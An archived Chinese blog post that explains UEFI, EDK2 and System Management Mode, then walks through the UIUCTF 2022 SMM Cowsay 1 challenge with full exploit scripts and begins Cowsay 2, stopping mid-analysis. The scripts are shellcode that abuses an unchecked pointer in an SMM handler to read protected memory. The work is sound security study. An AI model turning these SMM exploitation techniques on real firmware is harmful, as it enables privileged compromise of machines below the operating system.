---
title: uefi-pwn初识
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/36191
published_at: '2024-04-06'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- uefi
summary: hard
license: 版权归原作者所有
content_hash: sha256:b24a6d4c3c64a1a685fd3e0a59248538f5c5cf907993bad2443b33e1fa438b3e
---

> **原文标题**：uefi-pwn初识
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/36191>
> **发布日期**：2024-04-06 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 基础知识

UEFI即Unified Extensible Firmware Interface(**统一可扩展固件接口**)是一种个人电脑系统规格，用来定义操作系统与系统固件之间的软件界面,作为BIOS的替代方案

更多可见wiki<https://zh.wikipedia.org/wiki/%E7%B5%B1%E4%B8%80%E5%8F%AF%E5%BB%B6%E4%BC%B8%E9%9F%8C%E9%AB%94%E4%BB%8B%E9%9D%A2>

## UEFI组成

一般认为，UEFI由以下几个部分组成：

1. Pre-EFI初始化模块（PEI）
2. UEFI驱动程序执行环境（DXE）
3. UEFI驱动程序（UEFI driver）
4. 兼容性支持模块（CSM）
5. UEFI高层应用（UEFI Application）
6. GUID磁盘分区表
7. 系统管理模式（SMM）

Pre-EFI初始化程序在系统开机的时候最先得到执行，它负责最初的CPU，芯片组及主存的初始化工作，**紧接着加载UEFI的驱动程序执行环境（DXE）**。

当DXE被加载运行时，系统便具有了枚举并加载其他UEFI驱动程序的能力。DXE枚举并加载各种总线（包括PCI、SATA、USB、ISA）及硬件的UEFI驱动程序。例如一个具PCI-E总线接口的RAID存储适配器，其UEFI驱动程序一般会放置在这个设备的Option ROM中。在UEFI规范中，一种突破传统MBR磁盘分区结构限制的GUID磁盘分区系统（GPT）被引入，新结构中，磁盘的主分区数不再受限制（在MBR结构下，只能存在4个主分区），另外UEFI+GPT结合还可以支持2.1 TB以上硬盘。

在众多的分区类型中，EFI系统分区可以被UEFI固件访问，可用于存放操作系统的引导程序。UEFI固件通过执行EFI系统分区中的启动程序启动操作系统]。

CSM是在x86平台UEFI系统中的一个特殊的模块，它将为不具备UEFI引导能力的操作系统以及16位的传统Option ROM提供类似于传统BIOS的系统服务。

在加载操作系统后，UEFI的SMM程序继续执行，提供ACPI等服务

## SMM

> 系统管理模式（System Management mode）（以下简称SMM）是Intel在80386SL之后引入x86体系结构的一种CPU的执行模式。系统管理模式只能通过系统管理中断（System Management Interrupt, SMI）进入，并只能通过执行RSM指令退出。SMM模式对操作系统透明，换句话说，操作系统根本不知道系统何时进入SMM模式，也无法感知SMM模式曾经执行过。为了实现SMM，Intel在其CPU上新增了一个引脚SMI# Pin，当这个引脚上为高电平的时候，CPU会进入该模式。在SMM模式下一切被都屏蔽，包括所有的中断。SMM模式下的执行的程序被称作SMM处理程序，所有的SMM处理程序只能在称作系统管理内存（System Management RAM,SMRAM）的空间内运行。可以通过设置SMBASE的寄存器来设置SMRAM的空间。SMM处理程序只能由系统固件（如BIOS或UEFI）实现。
>
> [System Management Mode](https://en.wikipedia.org/wiki/System_Management_Mode) is documented in [Intel SDM](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html), Volume 3C, Chapter 30. It is the operating mode with highest privilege, and sometimes referred to as “ring -2”. This mode has higher privilege than an OS/kernel (ring 0) and even an hypervisor (ring -1). It can only be entered through a System Management Interrupt (SMI), it has a separate address space completely invisible to other operating modes, and full access to all physical memory, MSRs, control registers etc.

SMM有时被称作 `ring -2`,因为其具有最高级别权限**,唯一进入该模式的方式只有SMI**(系统管理中断)

处理器执行*SMM*代码的时候是在一个单独的地址空间（*SMRAM*）下完成的，并且这段地址空间在其他模式下是绝对不能被访问的

SMI 可以由软件使用 IO 端口 `0xB2` 触发(outb dx, al)，并且此功能可用于实现 SMM 和非 SMM 代码之间的某种受控通信机制。并通过`RSM`指令退出SMM

## UEFI与操作系统的关系

UEFI在概念上类似于一个低阶的操作系统，并且具有操控所有硬件资源的能力。不少人感觉它的不断发展将有可能代替现代的操作系统。事实上，EFI的缔造者们在第一版规范出台时就将EFI的能力限制于不足以威胁操作系统的统治地位。

首先，它只是硬件和预启动软件间的接口规范；其次，UEFI环境下**不提供中断的机制**，也就是说每个UEFI驱动程序必须用**轮询**（polling）的方式来检查硬件状态，并且需要以**解释**的方式运行，较操作系统下的机械码驱动效率更低；再则，UEFI系统不提供复杂的缓存器保护功能，它只具备简单的缓存器管理机制，具体来说就是指运行在x64或x86处理器的长模式或保护模式下，以最大寻址能力为限把缓存器分为一个平坦的段（Segment），所有的程序都有权限访问任何一段位置，并不提供真实的保护服务。

当UEFI所有组件加载完毕时，便会启动操作系统的启动程序，如果UEFI固件内置UEFI Shell，也可以启动UEFI Shell命令提示。UEFI应用程序（UEFI Application）和UEFI驱动程序（UEFI driver）是PE格式的.efi文件，可用C语言编写。在UEFI引导模式下，操作系统的启动程序也是UEFI应用程序，启动程序的EFI文件存储在EFI系统分区（ESP）上。

UEFI固件区分架构，在UEFI引导模式下，通常只能执行特定架构的UEFI操作系统和特定架构的EFI应用程序（EBC程序除外）。比如，采用64位UEFI固件的PC，在UEFI引导模式下只能执行64位操作系统启动程序；而在Legacy引导模式（即BIOS兼容引导模式）下，既可以执行16位的操作系统（如DOS），也可以执行32位操作系统和64位操作系统。

## EDK2

[tianocore/edk2: EDK II](https://github.com/tianocore/edk2/tree/master)

EDK2（EFI Development Kit II）是一个开源的项目，它提供了一个用于开发 UEFI（统一扩展固件接口）固件的全面工具和框架。

也是事实上的UEFI的实现

我们做的题目都是是基于EDK2,大多数时候给的是OVMF.fd

# 例题

## uictf2022-cowsay1

参考[CTFtime.org / UIUCTF 2022 / SMM Cowsay 1 / Writeup](https://ctftime.org/writeup/34881)

**learn interface**

### 摸索

我们收到的文件包含：

- 构建的挑战二进制文件以及 `qemu-system-x86_64` 二进制文件和启动脚本提供了在本地运行挑战所需的参数。
- 挑战赛的源代码是 EDK2（事实上的标准 UEFI 实现）和 QEMU 的一系列补丁，以及用于应用它们并构建所有内容的 `Dockerfile` 。
- 为远程运行的挑战而完成的构建的 EDK2 构建工件（即带有有用调试符号的二进制文件）。

运行挑战时，我们会收到以下消息：

```sh
UEFI Interactive Shell v2.2
EDK II
UEFI v2.70 (EDK II, 0x00010000)
Shell> binexec
 ____________________________________________________________________
/ Welcome to binexec!                                                \
| Type some shellcode in hex and I'll run it!                        |
|                                                                    |
| Type the word 'done' on a seperate line and press enter to execute |
\ Type 'exit' on a seperate line and press enter to quit the program /
 --------------------------------------------------------------------
                    \   ^__^
                     \  (oo)\_______
                        (__)\       )\/\
                            ||----w |
                            ||     ||

Address of SystemTable: 0x00000000069EE018
Address where I'm gonna run your code: 0x000000000517D100
```

其启动了一个[uefishell](https://github.com/pbatard/UEFI-Shell),事实上大多数uefi的题目使用的都是该开源软件,然后在其上进行一些patch

### 补丁

EDK2 补丁 `0003-SmmCowsay-Vulnerable-Cowsay.patch` 实现了一个名为 `SmmCowsay.efi` 的 UEFI SMM 驱动程序：该驱动程序将在 SMM 中运行，并注册一个要执行的处理程序（通过 `SmiHandlerRegister` 函数）在 SMM 中，打印文本的方式与owsay Linux 命令非常相似：

```c
Status = gSmst->SmiHandlerRegister (
                  SmmCowsayHandler,
                  &gEfiSmmCowsayCommunicationGuid,
                  &DispatchHandle
                  );
```

**当 SMI 发生时，EDK2 注册的 SMI 处理程序会遍历已注册处理程序的链接列表，并选择合适的处理程序来运行。**

下一个补丁 `0004-Add-UEFI-Binexec.patch` 实现了一个名为 `Binexec.efi` 的普通UEFI驱动程序，它将与我们交互（通过控制台输入/输出）并与 `SmmCowsay.efi` 驱动程序交互以打印我们在运行挑战时看到上面的问候横幅。

为了与 `SmmCowsay.efi` 驱动程序进行通信， `Binexec.efi` 通过 `EFI_SMM_COMMUNICATION_PROTOCOL` 结构体提供的 `->Communicate()` 方法发送一条“消息”：

```c
mSmmCommunication->Communicate(
    mSmmCommunication, // "THIS" pointer
    Buffer,            // Pointer to message of type EFI_SMM_COMMUNICATE_HEADER
    NULL
);
```

该函数将消息复制到全局变量中并触发软件 SMI 来处理它。该消息包含我们想要通信的SMM处理程序的GUID，进入SMM时在已注册处理程序的链表中搜索该GUID。

`Binexec.efi` 驱动程序将简单地在循环中运行，要求我们提供一些十六进制形式的代码，将其复制到 RWX 内存区域，然后跳转到其中（使用程序集包装器保存/恢复寄存器）。这意味着我们能够在 UEFI 驱动程序内运行任意代码，该驱动程序以超级用户模式（也称为 Ring 0）运行。

QEMU 补丁实现了一个自定义 MMIO 设备，该设备只需读取主机上的 `region4` 文件，并创建一个从物理地址 `0x44440000` 开始、大小为 `0x1000` 的 MMIO 内存区域。保存该文件的内容。这意味着访问地址 `0x44440000` 处的物理内存将调用 QEMU 设备读/写操作 ( `MemoryRegionOps` )，这将决定如何处理内存读/写。

读取操作处理程序 ( `uiuctfmmio_region4_read_with_attrs()` ) 执行检查，确保读取在传递给函数的 `MemTxAttrs` 结构中设置了 `.secure` 标志，这意味着读取由SMM发出。如果不是这种情况，则会返回一个假标志：

```c
static MemTxResult uiuctfmmio_region4_read_with_attrs(
    void *opaque, hwaddr addr, uint64_t *val, unsigned size, MemTxAttrs attrs)
{
    if (!attrs.secure)
        uiuctfmmio_do_read(addr, val, size, nice_try_msg, nice_try_len);
    else
        uiuctfmmio_do_read(addr, val, size, region4_msg, region4_len);
    return MEMTX_OK;
}
```

### EFI System Table

打印给我们的信息,还让我们获得了 `SystemTable` 的地址以及 shellcode 将复制（和运行）的地址。在 UEFI 规范上花费的时间可能超出了所需的时间，它包含了我们了解其含义所需的所有信息。

`SystemTable` 是 EFI 系统表，它是一个包含在 UEFI 驱动程序中执行任何操作所需的所有信息的结构。它保存了一堆指向其他结构的指针，这些结构实际上保存了另一堆指向 API 方法、配置变量等的指针。

> UEFI uses the EFI System Table, which contains pointers to the runtime and boot services tables. The definition for this table is shown in the following code fragments. Except for the table header, all elements in the service tables are pointers to functions as defined in [Services — Boot Services](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#services-boot-services) and [Services — Runtime Services](https://uefi.org/specs/UEFI/2.10/08_Services_Runtime_Services.html#services-runtime-services) . Prior to a call to [EFI_BOOT_SERVICES.ExitBootServices()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#efi-boot-services-exitbootservices) , all of the fields of the EFI System Table are valid. After an operating system has taken control of the platform with a call to *ExitBootServices()* , only the *Hdr* , *FirmwareVendor* , *FirmwareRevision* , *RuntimeServices* , *NumberOfTableEntries* , and *ConfigurationTable* fields are valid.

```c
typedef struct {
  EFI_TABLE_HEADER                 Hdr;
  CHAR16                           *FirmwareVendor;
  UINT32                           FirmwareRevision;
  EFI_HANDLE                       ConsoleInHandle;
  EFI_SIMPLE_TEXT_INPUT_PROTOCOL   *ConIn;
  EFI_HANDLE                       ConsoleOutHandle;
  EFI_SIMPLE_TEXT_OUTPUT_PROTOCOL  *ConOut;
  EFI_HANDLE                       StandardErrorHandle;
  EFI_SIMPLE_TEXT_OUTPUT_PROTOCOL  *StdErr;
  EFI_RUNTIME_SERVICES             *RuntimeServices;
  EFI_BOOT_SERVICES                *BootServices;
  UINTN                            NumberOfTableEntries;
  EFI_CONFIGURATION_TABLE          *ConfigurationTable;
} EFI_SYSTEM_TABLE;
```

我们现在感兴趣的是 EFI 系统表的 `BootServices` 字段，它保存指向 EFI 引导服务表的指针（参阅[EFI System Table — UEFI Specification documentation](https://uefi.org/specs/UEFI/2.10/04_EFI_System_Table.html#efi-boot-services-table)）：另一个表保存一堆针对不同 UEFI API 的有用函数指针。

> UEFI uses the EFI Boot Services Table, which contains a table header and pointers to all of the boot services. The definition for this table is shown in the following code fragments. Except for the table header, all elements in the EFI Boot Services Tables are prototypes of function pointers to functions as defined in [Services — Boot Services](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#services-boot-services) . The function pointers in this table are not valid after the operating system has taken control of the platform with a call to [EFI_BOOT_SERVICES.ExitBootServices()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#efi-boot-services-exitbootservices)

```c
#define EFI_BOOT_SERVICES_SIGNATURE 0x56524553544f4f42
#define EFI_BOOT_SERVICES_REVISION EFI_SPECIFICATION_VERSION

typedef struct {
  EFI_TABLE_HEADER     Hdr;

  //
  // Task Priority Services
  //
  EFI_RAISE_TPL        RaiseTPL;       // EFI 1.0+
  EFI_RESTORE_TPL      RestoreTPL;     // EFI 1.0+

    //
    // Memory Services
    //
    EFI_ALLOCATE_PAGES   AllocatePages;  // EFI 1.0+
    EFI_FREE_PAGES       FreePages;      // EFI 1.0+
    EFI_GET_MEMORY_MAP   GetMemoryMap;   // EFI 1.0+
    EFI_ALLOCATE_POOL    AllocatePool;   // EFI 1.0+
    EFI_FREE_POOL        FreePool;       // EFI 1.0+

    //
    // Event & Timer Services
    //
    EFI_CREATE_EVENT     CreateEvent;    // EFI 1.0+
    EFI_SET_TIMER        SetTimer;       // EFI 1.0+
    EFI_WAIT_FOR_EVENT   WaitForEvent;   // EFI 1.0+
    EFI_SIGNAL_EVENT     SignalEvent;    // EFI 1.0+
    EFI_CLOSE_EVENT      CloseEvent;     // EFI 1.0+
    EFI_CHECK_EVENT      CheckEvent;     // EFI 1.0+

    //
    // Protocol Handler Services
    //
    EFI_INSTALL_PROTOCOL_INTERFACE     InstallProtocolInterface;            // EFI 1.0+
    EFI_REINSTALL_PROTOCOL_INTERFACE   ReinstallProtocolInterface;          // EFI 1.0+
    EFI_UNINSTALL_PROTOCOL_INTERFACE   UninstallProtocolInterface;          // EFI 1.0+
    EFI_HANDLE_PROTOCOL                HandleProtocol;                      // EFI 1.0+
 VOID*   Reserved;    // EFI 1.0+
    EFI_REGISTER_PROTOCOL_NOTIFY       RegisterProtocolNotify;              // EFI  1.0+
    EFI_LOCATE_HANDLE                  LocateHandle;                        // EFI 1.0+
    EFI_LOCATE_DEVICE_PATH             LocateDevicePath;                    // EFI 1.0+
 EFI_INSTALL_CONFIGURATION_TABLE       InstallConfigurationTable;           // EFI 1.0+

    //
    // Image Services
    //
    EFI_IMAGE_UNLOAD               LoadImage;        // EFI 1.0+
    EFI_IMAGE_START                StartImage;       // EFI 1.0+
    EFI_EXIT                       Exit;             // EFI 1.0+
    EFI_IMAGE_UNLOAD               UnloadImage;      // EFI 1.0+
    EFI_EXIT_BOOT_SERVICES         ExitBootServices; // EFI 1.0+

    //
    // Miscellaneous Services
    //
    EFI_GET_NEXT_MONOTONIC_COUNT   GetNextMonotonicCount; // EFI 1.0+
    EFI_STALL                      Stall;                 // EFI 1.0+
    EFI_SET_WATCHDOG_TIMER         SetWatchdogTimer;      // EFI 1.0+

    //
    // DriverSupport Services
    //
    EFI_CONNECT_CONTROLLER         ConnectController;     // EFI 1.1
    EFI_DISCONNECT_CONTROLLER      DisconnectController;  // EFI 1.1+

    //
    // Open and Close Protocol Services
    //
    EFI_OPEN_PROTOCOL              OpenProtocol;           // EFI 1.1+
    EFI_CLOSE_PROTOCOL             CloseProtocol;          // EFI 1.1+
 EFI_OPEN_PROTOCOL_INFORMATION     OpenProtocolInformation;// EFI 1.1+

    //
    // Library Services
    //
    EFI_PROTOCOLS_PER_HANDLE       ProtocolsPerHandle;     // EFI 1.1+
    EFI_LOCATE_HANDLE_BUFFER       LocateHandleBuffer;     // EFI 1.1+
    EFI_LOCATE_PROTOCOL            LocateProtocol;         // EFI 1.1+
  EFI_UNINSTALL_MULTIPLE_PROTOCOL_INTERFACES  InstallMultipleProtocolInterfaces;    // EFI 1.1+
  EFI_UNINSTALL_MULTIPLE_PROTOCOL_INTERFACES UninstallMultipleProtocolInterfaces;   // EFI 1.1+*

    //
    // 32-bit CRC Services
    //
    EFI_CALCULATE_CRC32    CalculateCrc32;     // EFI 1.1+

    //
    // Miscellaneous Services
    //
    EFI_COPY_MEM           CopyMem;        // EFI 1.1+
    EFI_SET_MEM            SetMem;         // EFI 1.1+
    EFI_CREATE_EVENT_EX    CreateEventEx;  // UEFI 2.0+
  } EFI_BOOT_SERVICES;
```

### 尝试

尝试一下执行shellcode

```sh
$ pwn asm -c amd64 'mov rax, qword ptr [0x44440000]; mov rbx, qword ptr [0x44440008]'
488b042500004444488b1c2508004444
----- snip -----

488b042500004444488b1c2508004444
done
Running...
RAX: 0x6E7B667463756975 RBX: 0x2179727420656369 RCX: 0x0000000000000000
...
----- snip -----

$ python3
>>> (0x6E7B667463756975).to_bytes(8, "little")
b'uiuctf{n'
>>> (0x2179727420656369).to_bytes(8, "little")
b'ice try!'
```

QEMU 补丁按预期工作：MMIO 驱动程序发现我们没有从系统管理模式读取内存，并给了我们假标志。即使我们确实可以访问物理内存，我们仍然无法通过在 `Binexec.efi` 驱动程序中运行代码来读取该标志。我们需要从系统管理模式中读取它。

### 漏洞点

题目给出了打在uefishell上的patch

```c
+VOID
+Cowsay (
+  IN CONST CHAR16 *Message
+  )
+{
+  EFI_SMM_COMMUNICATE_HEADER *Buffer;
+
+  Buffer = AllocateRuntimeZeroPool(sizeof(*Buffer) + sizeof(CHAR16 *));
+  if (!Buffer)
+    return;
+
+  Buffer->HeaderGuid = gEfiSmmCowsayCommunicationGuid;
+  Buffer->MessageLength = sizeof(CHAR16 *);
+  *(CONST CHAR16 **)&Buffer->Data = Message;
+
+  mSmmCommunication->Communicate(
+    mSmmCommunication,
+    Buffer,
+    NULL
+  );
```

如上所述，普通 UEFI 驱动程序可以通过此“SmmCommunication”协议与注册了适当处理程序的 SMM UEFI 驱动程序进行通信，并且数据通过指向 `EFI_SMM_COMMUNICATE_HEADER` 结构的指针传递：

```c
typedef struct {
  EFI_GUID HeaderGuid;
  UINTN MessageLength;
  UINT8 Data[ANYSIZE_ARRAY];
} EFI_SMM_COMMUNICATE_HEADER;
```

注意到传递的消息实质上一个指针

`*(CONST CHAR16 **)&Buffer->Data = Message;`

在这种情况下，发送的消息只是一个指针，它按原样复制到 `->Data` 数组成员中。换句话说， `Binexec.efi` 发送一个指向要通过 `mSmmCommunication->Communicate` 打印到 `SmmCowsay.efi` 的字符串的指针。如果我们看一下 `SmmCowsay.efi` 处理指针，我们可以看到它没有以任何特殊方式处理。它只是按原样传递给打印函数：

```c
EFI_STATUS
EFIAPI
SmmCowsayHandler (
    IN EFI_HANDLE  DispatchHandle,
    IN CONST VOID  *Context         OPTIONAL,
    IN OUT VOID    *CommBuffer      OPTIONAL,
    IN OUT UINTN   *CommBufferSize  OPTIONAL
    )
{
    DEBUG ((DEBUG_INFO, "SmmCowsay SmmCowsayHandler Enter\n"));

    if (!CommBuffer || !CommBufferSize || *CommBufferSize < sizeof(CHAR16 *))
        return EFI_SUCCESS;

    Cowsay(*(CONST CHAR16 **)CommBuffer); // <== pointer passed *as is* here

    DEBUG ((DEBUG_INFO, "SmmCowsay SmmCowsayHandler Exit\n"));

    return EFI_SUCCESS;
}
```

这意味着我们可以将任意指针传递给 `SmmCowsay` 驱动程序，它会很乐意为我们读取给定地址处的内存，并将其显示在控制台上，就像它是一个以 NUL 结尾的 `CHAR16` 的 `EFI_SMM_COMMUNICATE_HEADER` ，并通过 `mSmmCommunication->Communicate` 将其传递给 SMM 驱动程序，我们可以将其获取为我们打印旗帜！

但是我们如何获得这个“SmmCommunication”协议来调用它的 `->Communicate()` 方法呢？看一下 `Binexec.efi` 中的代码， `mSmmCommunication` 只是将正确的 GUID 传递给 `BootServices->LocateProtocol()` 获得的指针，如下所示：

```c
Status = gBS->LocateProtocol(
    &gEfiSmmCommunicationProtocolGuid,
    NULL,
    (VOID **)&mSmmCommunication
    );
```

那么我们现在需要做的就是想办法调用cowsay,并将flag的地址作为参数传送

我们需要得到 `SystemTable->BootServices->LocateProtocol` 。理论上，由于 EDK2 没有应用 ASLR，所有地址在我们的工作环境（本地和远程）中都是固定的，因此我们可以获取我们需要的任何函数的地址并直接调用

### 利用

#### Step 1: get LocateProtocol

`LocateProtocol` 函数在 `BootServices` 表 ( `gBS` ) 中提供，实际上我们在 `SystemTable` 中有一个指针。我们知道 `SystemTable` 的地址，因为程序将其打印到控制台了,但实际上因为edk2不支持任何aslr技术,所以哪怕不给,也能够调试获得

我们看LocateProtocol函数,其可以根据给定guid定位到protocol或者服务的地址,并将其存储在r8指向的空间(返回一个指向protocol的指针)

> **Summary**
>
> Returns the first protocol instance that matches the given protocol.
>
> **Prototype**
>
> ```
> typedef
> EFI_STATUS
> (EFIAPI *EFI_LOCATE_PROTOCOL) (
>   IN EFI_GUID                            *Protocol,
>   IN VOID                                *Registration OPTIONAL,
>   OUT VOID                               **Interface
>  );
> ```
>
> **Parameters**
>
> - Protocol
>
>   Provides the protocol to search for.
> - Registration
>
>   Optional registration key returned from [EFI_BOOT_SERVICES.RegisterProtocolNotify()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html?highlight=locateprotocol#efi-boot-services-registerprotocolnotify) . If *Registration* is NULL, then it is ignored.
> - Interface
>
>   On return, a pointer to the first interface that matches *Protocol* and *Registration*.
>
> **Description**
>
> The **LocateProtocol**() function finds the first device handle that support *Protocol*, and returns a pointer to the protocol interface from that handle in *Interface*. If no protocol instances are found, then *Interface* is set to NULL.
>
> If *Interface* is NULL, then EFI_INVALID_PARAMETER is returned.
>
> If *Protocol* is NULL, then EFI_INVALID_PARAMETER is returned.
>
> If *Registration* is NULL, and there are no handles in the handle database that support *Protocol*, then EFI_NOT_FOUND is returned.
>
> If *Registration* is not NULL, and there are no new handles for *Registration*, then EFI_NOT_FOUND is returned.
>
> **Status Codes Returned**
>
> | EFI_SUCCESS | A protocol instance matching *Protocol* was found and returned in *Interface*. |
> | --- | --- |
> | EFI_INVALID_PARAMETER | *Interface* is NULL. *Protocol* is NULL. |
> | EFI_NOT_FOUND | No protocol instances were found that match Protocol and *Registration*. |

我们首先通过几个简单的mov获得protocol的地址

```py
code = asm(f'''
    mov rax, {system_table}
    mov rax, qword ptr [rax + 96]  /* SystemTable->BootServices */
    mov rbx, qword ptr [rax + 64]  /* BootServices->AllocatePool */
    mov rcx, qword ptr [rax + 320] /* BootServices->LocateProtocol */
''')
conn.sendline(code.hex().encode() + b'\ndone')

conn.recvuntil(b'RBX: 0x')
AllocatePool = int(conn.recvn(16), 16) # useful for later
conn.recvuntil(b'RCX: 0x')
LocateProtocol = int(conn.recvn(16), 16)

log.success('BootServices->AllocatePool   @ 0x%x', AllocatePool)
log.success('BootServices->LocateProtocol @ 0x%x', LocateProtocol)
```

可以看到我们还获取了一个指针`BootServices->AllocatePool`,这个之后再说

#### Step 2: get mSmmCommunication

现在为了定位 `mSmmCommunication` 我们需要将一个指向协议 GUID 的指针传递给 `LocateProtocol` ，以及一个指向应存储结果指针的位置的指针。我们已经有一个可用的 RWX 内存区域（编写 shellcode 的区域），所以我们使用它。

此外,EDK2 的补丁 `0005-PiSmmCpuDxeSmm-Open-up-all-the-page-table-access-res.patch` 将页表的所有条目设置为 RWX : )

```py
# Taken from EDK2 source code (or opening Binexec.efi in a disassembler)
gEfiSmmCommunicationProtocolGuid = 0x32c3c5ac65db949d4cbd9dc6c68ed8e2

code = asm(f'''
    /* LocateProtocol(gEfiSmmCommunicationProtocolGuid, NULL, &protocol) */
    lea rcx, qword ptr [rip + guid]
    xor rdx, rdx
    lea r8, qword ptr [rip + protocol]
    mov rax, {LocateProtocol}
    call rax

    test rax, rax
    jnz fail

    mov rax, qword ptr [rip + protocol] /* mSmmCommunication */
    mov rbx, qword ptr [rax]            /* mSmmCommunication->Communicate */
    ret

fail:
    ud2

guid:
    .octa {gEfiSmmCommunicationProtocolGuid}
protocol:
''')
conn.sendline(code.hex().encode() + b'\ndone')

conn.recvuntil(b'RAX: 0x')
mSmmCommunication = int(conn.recvn(16), 16)
conn.recvuntil(b'RBX: 0x')
Communicate = int(conn.recvn(16), 16)

log.success('mSmmCommunication              @ 0x%x', mSmmCommunication)
log.success('mSmmCommunication->Communicate @ 0x%x', Communicate)
```

#### Step 3: getflag

现在，我们可以为 `SmmCowsay` 制作一条消息，其中包含指向标志的指针，并让它通过使用正确的参数调用 `mSmmCommunication->Communicate` 来为我们打印它。

```py
# Taken from 0003-SmmCowsay-Vulnerable-Cowsay.patch
gEfiSmmCowsayCommunicationGuid = 0xf79265547535a8b54d102c839a75cf12

code = asm(f'''
    /* Communicate(mSmmCommunication, &buffer, NULL) */
    mov rcx, {mSmmCommunication}
    lea rdx, qword ptr [rip + buffer]
    xor r8, r8
    mov rax, {Communicate}
    call rax

    test rax, rax
    jnz fail
    ret

fail:
    ud2

buffer:
    .octa {gEfiSmmCowsayCommunicationGuid} /* Buffer->HeaderGuid */
    .quad 8                                /* Buffer->MessageLength */
    .quad 0x44440000                       /* Buffer->Data */
''')
conn.sendline(code.hex().encode() + b'\ndone')

# Check output to see if things work
conn.interactive()
```

看起来一切都完美了,但实际上这个脚本并不能成功跑通

`RAX - 800000000000000F, RCX - 00000000000000B2, RDX - 00000000000000B2`

返回值RAX是`800000000000000F`,通过UEFI的状态码表 [Status Codes — UEFI Specification 2.10 documentation](https://uefi.org/specs/UEFI/2.10/Apx_D_Status_Codes.html),我们可以得知这代表EFI_ACCESS_DENIED

尽管出题人明确添加了 EDK2 补丁以将 SMM 页表 ( `0005-PiSmmCpuDxeSmm-Open-up-all-the-page-table-access-res.patch` ) 中的所有内存标记为 RWX，但仍然对 SMM 通信执行健全性检查正如我们在 [EDK2 源代码](https://github.com/tianocore/edk2/blob/7c0ad2c33810ead45b7919f8f8d0e282dae52e71/MdePkg/Library/SmmMemLib/SmmMemLib.c#L163)中看到的那样，**不允许communicate()函数的第二个参数缓冲区存在于不受信任或无效的内存区域（如我们的 shellcode 中使用的内存区域）**

不过当我们查看上面 `Binexec.efi` 的代码，在 `Cowsay()` 函数中， `EFI_SMM_COMMUNICATE_HEADER` 实际上是使用库函数 `AllocateRuntimeZeroPool()` 分配的。

这个函数同样存在于`BootServices`，但可以使用 `BootServices->AllocatePool()` 或 `BootServices->AllocatePages()` 指定我们要分配的内存“类型”来分配内存。我们想要的 `EFI_MEMORY_TYPE` 是类型 `EfiRuntimeServicesData` ，可以从 SMM 访问它。

```py
EfiRuntimeServicesData = 6

code = asm(f'''
    /* AllocatePool(EfiRuntimeServicesData, 0x1000, &buffer) */
    mov rcx, {EfiRuntimeServicesData}
    mov rdx, 0x1000
    lea r8, qword ptr [rip + buffer]
    mov rax, {AllocatePool}
    call rax

    test rax, rax
    jnz fail

    mov rax, qword ptr [rip + buffer]
    ret

fail:
    ud2

buffer:
''')
conn.sendline(code.hex().encode() + b'\ndone')

conn.recvuntil(b'RAX: 0x')
buffer = int(conn.recvn(16), 16)
log.success('Allocated buffer @ 0x%x', buffer)

code = asm(f'''
    /* Copy data into allocated buffer */
    lea rsi, qword ptr [rip + data]
    mov rdi, {buffer}
    mov rcx, 0x20
    cld
    rep movsb

    /* Communicate(mSmmCommunication, buffer, NULL) */
    mov rcx, {mSmmCommunication}
    mov rdx, {buffer}
    xor r8, r8
    mov rax, {Communicate}
    call rax

    test rax, rax
    jnz fail
    ret

fail:
    ud2

data:
    .octa {gEfiSmmCowsayCommunicationGuid} /* Buffer->HeaderGuid */
    .quad 8                                /* Buffer->MessageLength */
    .quad 0x44440000                       /* Buffer->Data */
''')

conn.sendline(code.hex().encode())
conn.sendline(b'done')
```

最后还有一个问题

`IN CONST CHAR16 *Message`

cowsay函数中调用的信息是UTF-16的,所以flag之会打印一半

不过将data中的0x44440000加上1即可,然后拼接一下

## uictf2022-cowsay2

**learn rop**

### 题目信息

这个cowsay总共有三题都做一下

题目描述

```
We asked that engineer to fix the issue, but I think he may have left a backdoor disguised as debugging code.
```

题目环境与之前基本一样,但 `SmmCowsay.efi` 驱动程序的代码已更改。此外，我们不再拥有全局 RWX 内存，因为第五个 EDK2 补丁 ( `0005-PiSmmCpuDxeSmm-Protect-flag-addresses.patch` ) 现在不会解锁页表条目权限，而是显式地将包含该标志的内存区域设置为读保护！

```c
SmmSetMemoryAttributes (
  0x44440000,
  EFI_PAGES_TO_SIZE(1),
  EFI_MEMORY_RP//read protect
  );
```

这意味着flag不可读了

提交消息中也给出了提示：

```
From: YiFei Zhu <zhuyifei@google.com>
Date: Mon, 28 Mar 2022 17:55:14 -0700
Subject: [PATCH 5/8] PiSmmCpuDxeSmm: Protect flag addresses

So attacker must disable paging or overwrite page table entries
(which would require disabling write protection in cr0... so, the
latter is redundant to former)
```

EDK2 SMI 处理程序所做的第一件事是设置 4 级页表并启用 64 位长模式，因此 SMM 代码在带有页表的 64 位模式下运行。

页表中存储的虚拟地址与物理地址1:1对应，因此页表本身仅作为管理不同内存区域权限的一种方式（例如，不包含代码的页的页表项将具有NX 位设置）。标志页（ `0x44440000` ）被标记为“读保护”，这仅意味着相应的页表条目将清除当前位，因此任何访问都将导致页错误。

之前binexec的cowsay数据使用指针传输

```c
+  Buffer->HeaderGuid = gEfiSmmCowsayCommunicationGuid;
+  Buffer->MessageLength = MessageLen;
+  CopyMem(Buffer->Data, Message, MessageLen);
```

但现在直接使用数据传输

### 漏洞

让我们看看 `SmmCowsay.efi` 的更新代码。现在通讯情况如何？我们有一个新的 `mDebugData` 结构：

```c
struct {
  CHAR16 Message[200];
  VOID EFIAPI (* volatile CowsayFunc)(IN CONST CHAR16 *Message, IN UINTN MessageLen);
  BOOLEAN volatile Icebp;
  UINT64 volatile Canary;
} mDebugData;
```

该结构保存一个 `->CowsayFunc` 函数指针，该指针在驱动程序初始化时设置：

```c
mDebugData.CowsayFunc = Cowsay;
```

